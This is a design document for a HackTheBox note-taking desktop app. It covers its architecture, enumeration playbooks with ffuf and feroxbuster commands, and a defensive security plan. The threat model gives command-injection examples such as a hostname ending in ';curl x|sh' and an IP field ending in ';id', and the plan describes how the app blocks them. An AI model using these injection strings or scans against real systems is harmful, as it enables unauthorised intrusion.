# HTB Notepad — Design

A local-first, methodology-driven notebook for HackTheBox: guided enumeration, structured capture of findings, and a learning loop that improves your playbooks over time.

## 1. Decisions

| Area | Choice |
|---|---|
| Platform | Tauri v2 desktop app on the Windows host |
| UI | Svelte 5 + TypeScript |
| Editor | CodeMirror 6, Obsidian-style live preview |
| Backend | Thin Rust layer: file I/O, parsing, indexing, ingest |
| Storage | Markdown files are the source of truth; SQLite + FTS5 is a rebuildable index |
| Attack env | Parrot OS VM (default) or Kali VM on the same PC, chosen via environment profiles (§5.1) |
| Tool integration (v1) | Copy commands out, paste or import output back in. No command execution. |
| VM bridge | Optional shared-folder **inbox** for nmap XML and other output (hardened, see §6) |
| Playbooks | Seeded with common HTB methodology, editable as YAML |

## 2. Core concepts

- **Box:** one workspace per machine. Holds IP, domain, OS, difficulty, status and current phase.
- **Phases and milestones:** phases are what you're working on (`recon` → `enum` → `foothold` → `privesc` → `retro`). User and Root are milestones you tick off between them, each stamped with the time you got it. The tracker shows Recon · Enum · Foothold · ◆User · PrivEsc · ◆Root · Retro.
- **Variables:** `{{IP}}`, `{{DOMAIN}}`, `{{LHOST}}`, `{{WL_*}}` and so on, set once per box (LHOST and wordlists set globally).
- **Service cards:** one per open port, created from nmap import, each with the matching playbook attached.
- **Playbooks:** rule-triggered checklists of steps with copy-ready commands. Each step can be marked `todo`, `done`, `skipped` or `found`. Marking `found` prompts a short note that goes into the timeline.
- **Loot:** structured credentials, users, hashes, files and flags.
- **Timeline:** append-only, timestamped log (notes, pasted output, step results), including dead ends.
- **Techniques:** cross-box knowledge notes linked with `[[wikilinks]]`, with backlinks showing every box that used them.
- **Retrospective:** per-box template covering what worked, what wasted time and what was learned. Improvements feed back into the playbooks.

## 3. Architecture

```
┌──────────── Tauri app (Windows host) ────────────┐
│ UI (Svelte 5): editor, box dashboard, playbook   │
│ cards, loot panels, command palette (Ctrl+K)     │
├──────── IPC: narrow, typed Tauri commands ───────┤
│ Rust core                                        │
│  vault/    read/write md, atomic saves, watcher  │
│  index/    SQLite + FTS5, links, frontmatter     │
│  parse/    nmap XML/normal/grepable → services   │
│  playbook/ trigger rules + safe templating       │
│  ingest/   inbox quarantine → validate → import  │
└──────────────────────────────────────────────────┘
          ▲ clipboard / inbox (untrusted)
     Parrot / Kali VM
```

The frontend never touches the filesystem directly. Every operation goes through a small set of Rust commands.

## 4. Vault layout

```
vault/
  boxes/<Name>/
    box.md            frontmatter: ip, domain, os, difficulty, status, phase, vars
    timeline.md       append-only log
    loot.md           structured tables (frontmatter) + notes
    services/<port>-<svc>.md
    scans/            imported, sanitized scan files
  techniques/*.md
  playbooks/*.yaml
  profiles/parrot.yaml, kali.yaml
  templates/*.md
  .index/index.db     cache (gitignored, rebuildable)
```

Saves are atomic: write to a temp file, fsync, then rename.

### 4.1 box.md frontmatter (M1)

```yaml
---
type: box
name: Lame
ip: 10.10.10.3
domain: lame.htb
hosts: [dev.lame.htb]
os: linux            # linux | windows | other
difficulty: easy     # easy | medium | hard | insane | unknown
profile: parrot      # parrot | kali
phase: foothold      # recon | enum | foothold | privesc | retro
user_owned: 2026-11-08T02:19:26-05:00   # empty until owned
root_owned:
retired: false
created: 2026-11-08T02:19:25-05:00
vars:
  LPORT: 4444
---
```

- **Strict subset:** frontmatter is parsed by a strict YAML subset (`src-tauri/src/frontmatter.rs`): scalars, inline lists, and one-level maps or lists. Anchors, aliases, tags and multi-line strings are rejected, so YAML bombs aren't possible.
- **Validation on read:** every value is re-validated each time the file is read, so a bad hand edit (e.g. `ip: 10.10.10.3;id`) shows an error banner instead of reaching a command. Fixing the file clears it.
- **Hand edits are kept:** keys you add yourself survive app updates.
- **Templates:** the body comes from `templates/new-box.md` if the vault has one (placeholders `{{NAME}} {{IP}} {{DOMAIN}} {{OS}} {{DIFFICULTY}} {{DATE}}`), otherwise from a built-in template.

### 4.2 timeline.md (M1)

Append-only from the app; you can still edit it by hand. Each entry looks like this:

```
### 2026-11-08 02:19 · foothold · output

<text, or a code block for command/output>
```

- **Kinds:** `created`, `phase`, `milestone` (automatic) and `note`, `finding`, `dead end`, `command`, `output` (quick log, Ctrl+L).
- **Pasted output:** stripped of ANSI/OSC escape sequences and control characters, and wrapped in a fence longer than any backtick run inside it, so it can't break out of the code block.

## 5. Playbook format

```yaml
id: http
triggers: { service: [http, https, http-proxy], ports: [80, 443, 8080, 8443] }
steps:
  - title: Vhost fuzzing
    cmd: ffuf -u http://{{IP}} -H "Host: FUZZ.{{DOMAIN}}" -w {{WL_SUBDOMAINS}} -fs {{FS}}
    learn: "[[Virtual hosts]]"
  - title: Directory busting
    cmd: feroxbuster -u http://{{DOMAIN}} -w {{WL_DIRS}}
```

Seed playbooks: recon (nmap full/UDP), HTTP, SMB, FTP, SSH, DNS, SNMP, LDAP/AD/Kerberos, MSSQL/MySQL, WinRM/RDP, Linux privesc, Windows privesc, password attacks, shells and file transfer.

### 5.1 Environment profiles (Parrot default, Kali supported)

Playbooks never hardcode distro paths or tool names. They reference **profile variables**, and the active profile fills them in. Profiles are YAML files in `vault/profiles/`, and **Parrot Security is the default**.

```yaml
# profiles/parrot.yaml
id: parrot
name: Parrot Security
vars:
  LHOST_IFACE: tun0
  WL_DIRS: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
  WL_SUBDOMAINS: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
  WL_PASSWORDS: /usr/share/wordlists/rockyou.txt
  INBOX_MOUNT: /mnt/htb-inbox
tools:            # preferred tool -> fallback if not installed
  feroxbuster: gobuster
  netexec: crackmapexec
install_hint: sudo apt install {{PKG}}
```

`profiles/kali.yaml` has the same shape, with Kali's defaults.

- **Tool fallbacks:** each playbook step declares a `tool:`. If the profile marks that tool as missing, the card shows the fallback command and an install hint instead. Parrot's default install doesn't match Kali's, for example in which tools are preinstalled and whether `rockyou.txt` is compressed (`rockyou.txt.gz`).
- **First-run check:** an optional "verify environment" snippet that you copy into the VM. It runs `command -v` / `test -f` checks, and you paste the result back so the app can mark tools and wordlists as present or missing. Nothing runs automatically.
- **Per-box override:** a box can pin a profile, for example a box solved on Kali stays reproducible.
- Both distros are Debian-based, so `apt` hints, the `vboxsf`/`open-vm-tools` mounts and the shell quoting rules are shared.

## 6. Security plan

### 6.1 Threat model

The attack VM (Parrot or Kali) talks to hostile networks: HTB targets, and other players on shared VPN labs who can reach your tun0 IP. Assume the VM **may be compromised**, and treat **everything that originates there as untrusted**. That includes scan output (attacker-controlled banners, hostnames, HTTP titles), pasted text and inbox files.

Assets to protect: the Windows host, the vault's integrity, and the app's IPC (a script running in the webview could call backend commands).

Primary risks:
1. Bridge abuse: the VM writes malicious files into the host (path traversal, symlinks, oversized files, executables).
2. Parser attacks: XXE, entity expansion ("billion laughs"), deeply nested XML.
3. Stored XSS: banner or markdown content executes script in the webview and then calls IPC.
4. Command injection via templating: a malicious hostname such as `a.htb;curl x|sh` gets substituted into a command you paste into your terminal.
5. Terminal/clipboard tricks: ANSI escape sequences, bidi/zero-width Unicode hiding what a command really does.
6. Supply chain: compromised npm or cargo dependencies.
7. Data exposure: loot and writeups leaking through sync or git. HTB rules also forbid publishing writeups for active machines.

### 6.2 VM ↔ host bridge (shared-folder inbox)

- **Dedicated inbox only.** Share a single empty folder (e.g. `E:\HTB-Inbox`). Never share the vault, a drive or your user profile.
- **VM mount options (Parrot and Kali):** mount only the inbox at `/mnt/htb-inbox` with `noexec,nosuid,nodev`. Don't use VirtualBox auto-mount, which mounts under `/media/sf_*` with default options. Disable drag-and-drop.
  - VirtualBox: `sudo mount -t vboxsf -o noexec,nosuid,nodev,uid=$(id -u),gid=$(id -g) htb-inbox /mnt/htb-inbox`
  - VMware: `sudo vmhgfs-fuse .host:/htb-inbox /mnt/htb-inbox -o noexec,nosuid,nodev,allow_other`
  - Parrot ships with AppArmor enabled. Optionally confine tools that write to the inbox, and keep it out of firejail-whitelisted home paths.
- **Clipboard:** bidirectional is needed for the copy/paste workflow, but only the user's explicit actions move data. The app never reads the clipboard on its own.
- **Ingest pipeline (Rust, `ingest/`):**
  1. The watcher sees a new file. It debounces and waits until the size is stable.
  2. Reject symlinks, junctions, reparse points, hard links (link count > 1), directories and alternate data streams.
  3. Canonicalize the path and verify it is still inside the inbox root.
  4. Allowlist extensions (`.xml .nmap .gnmap .txt .log`), check magic and content (UTF-8 text only), and cap the size (e.g. 20 MB).
  5. Copy into an app-owned quarantine directory **under a generated name**. The original filename is never used as a path.
  6. Parse and validate, then show an import preview the user must confirm before anything enters the vault.
  7. Delete the inbox file after a successful import.
- The app **never executes, opens with a shell or previews as HTML** anything from the inbox.

### 6.3 Parsing

- XML via `quick-xml` with **DOCTYPE rejected outright**: no DTDs, no entities, no external resolution. Cap nesting depth and element count.
- Every parsed field is validated: IPs parse as `IpAddr`, ports as `u16`, hostnames must match strict DNS label rules, and banners are stored as inert text.
- Parsers are fuzzed with `cargo fuzz` against nmap XML and text inputs.

### 6.4 Webview / XSS hardening (Tauri v2)

- **Strict CSP:** `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'; connect-src ipc: http://ipc.localhost; img-src 'self' data: asset:`. No `unsafe-eval`, no `unsafe-inline` scripts, no remote origins.
  - `style-src` allows `'unsafe-inline'`, because CodeMirror injects its styles at runtime and the Svelte UI uses inline style attributes. Script injection stays blocked.
  - Don't set `frame-src`. Tauri adds the isolation iframe's per-launch origin (`isolation-<uuid>.localhost`) itself, and an explicit `frame-src` blocks it. Found during M0 testing.
- **Markdown rendering:** raw HTML disabled, with the output also passed through DOMPurify as a second layer. No remote images; external images are shown as a placeholder link.
- **Links:** `http(s)` only, opened in the system browser after confirmation, never inside the app. `javascript:`, `file:` and `data:` links are blocked.
- **Untrusted text** (banners, pasted output) is rendered as escaped text or in code blocks only, never interpreted.
- **Tauri capabilities:** least privilege. No `shell` plugin, no generic `fs` plugin exposed to JS. Only the app's own narrow commands are available, each validating its inputs (paths are vault-relative IDs, resolved and checked in Rust).
- Use the Tauri **isolation pattern** so IPC messages pass through a sandboxed validator.
- Devtools disabled in release builds. No remote content is ever loaded.

### 6.5 Safe command templating

- Variables have **types**: `ip`, `hostname`, `port`, `path`, `string`. Values are validated on entry and again on substitution.
- Substitutions are **shell-quoted** by default. Raw insertion requires an explicit `{{!VAR}}` in the playbook author's own YAML.
- Before copying, the app shows a warning badge if the final command contains shell metacharacters that didn't come from the template itself.
- When copying commands and ingesting pastes, strip or flag ANSI/control characters, bidi overrides and zero-width characters.

### 6.6 Data at rest

- Loot is HTB-only data, plaintext by default for simplicity. An optional later setting encrypts `loot.md` values with Windows DPAPI.
- Never store `.ovpn` files or real personal credentials in the vault. The app warns if it detects them.
- The default `.gitignore` excludes `.index/` and `loot.md`. An "export writeup" step strips loot and lets you mark boxes as active or retired, and blocks public export of active ones.
- Recommend keeping the vault out of cloud-sync folders, or encrypting it if it is synced.

### 6.7 Supply chain and build

- Keep dependencies minimal. Commit lockfiles, run `npm ci`, run `cargo deny` and `cargo audit` in CI, and run `npm audit`.
- Pin exact versions and review updates.
- No auto-updater in v1. If one is added later, it must be Tauri's signed updater.
- Sign release builds.

### 6.8 VM hygiene (operational, documented in-app)

Take VM snapshots (Parrot or Kali) before each box, use a host-only network plus the VPN, and keep the VM firewalled from LAN services on the host.

### 6.9 Where it lives in code (M0)

| Control | File |
|---|---|
| Path validation, link refusal, atomic writes | `src-tauri/src/vault.rs` (unit-tested) |
| IPC surface | `src-tauri/src/commands.rs` |
| Per-command permissions | `src-tauri/build.rs` + `src-tauri/capabilities/main.json` |
| Isolation hook (command allowlist) | `isolation/index.js` |
| CSP | `src-tauri/tauri.conf.json` |

When you add a command, update all four of the first places, or the call is refused.

## 7. Performance budgets

- Cold start under 500 ms, switching boxes under 50 ms.
- FTS search under 50 ms across 1,000+ notes.
- Typing latency under 16 ms. Long lists (timeline, scan output) are virtualized.
- Indexing is incremental and runs off the UI thread.
- Effects: a separate layer, toggleable, honours `prefers-reduced-motion`, no idle CPU/GPU use.

## 8. Milestones

- **M0 Skeleton (done):** Tauri v2 + Svelte 5 scaffold, CSP and capabilities locked down from day one, open vault, file tree, CodeMirror live-preview editor, atomic autosave.
- **M1 Box workspace (done):** new-box wizard (Ctrl+Shift+B), box header with copyable IP, hosts, `/etc/hosts` line and variables, typed and validated variables, phase and milestone tracker that logs automatically, timeline quick-log (Ctrl+L) with paste sanitizing.
- **M2 Enumeration engine:** nmap import (paste and file), hardened inbox ingest, service cards, seeded playbooks, Parrot/Kali environment profiles, safe templating.
- **M3 Knowledge:** loot panels, wikilinks and backlinks, FTS search, command palette.
- **M4 Learning loop:** retrospectives, technique stats, writeup export with loot stripping and the active-box guard.
- **M5 Fun:** flag-capture decrypt/glitch, "PWNED" stamp, boot screen, themes.

## 9. Development

Requirements: Node 24+, Rust stable (MSVC), and WebView2, which ships with Windows 11.

| Task | Command |
|---|---|
| Install dependencies | `npm ci` |
| Run with hot reload | `npm run tauri dev` |
| Type-check the frontend | `npm run check` |
| Rust tests and lints | `cargo test` / `cargo clippy --all-targets` (in `src-tauri/`) |
| Release build and installer | `npm run tauri build` |

Notes:
- TypeScript is pinned to 6.x because `svelte-check` doesn't support TypeScript 7 yet.
- `npm audit` reports 2 low-severity advisories in `deepmerge`, pulled in by `@sveltejs/vite-plugin-svelte`. It's build-time only, nothing in the shipped app uses it, and there's no fix upstream yet. Re-check on upgrades.
